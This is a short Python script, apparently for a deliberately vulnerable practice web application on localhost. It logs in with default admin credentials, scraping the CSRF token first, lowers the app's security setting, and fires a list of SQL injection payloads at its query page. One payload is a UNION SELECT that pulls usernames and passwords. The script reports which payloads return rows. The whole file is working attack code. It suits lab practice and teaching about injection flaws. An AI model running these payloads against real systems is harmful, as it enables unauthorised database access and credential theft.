import requests, sys, re

target = sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:8080"
s = requests.Session()

# 1. grab the login CSRF token
r = s.get(f"{target}/login.php")
m = re.search(r"user_token'\s*value='([0-9a-f]+)'", r.text)
token = m.group(1) if m else ""

# 2. log in
s.post(f"{target}/login.php",
       data={"username": "admin", "password": "password", "Login": "Login", "user_token": token})

# 3. force security = low
s.post(f"{target}/security.php", data={"security": "low", "seclev_submit": "Submit"})

# 4. fire SQL injection payloads
payloads = [
    "1",
    "1' OR '1'='1",
    "1' OR 1=1 -- -",
    "1' UNION SELECT user, password FROM users -- -",
    "' OR 'x'='x",
]
print(f"Sending SQL injection payloads to {target}\n")
for p in payloads:
    r = s.get(f"{target}/vulnerabilities/sqli/", params={"id": p, "Submit": "Submit"})
    dumped = r.text.lower().count("first name")
    print(f"[{'HIT' if dumped else '---'}] rows returned: {dumped:2d}  | payload: {p}")
print("\nDone.")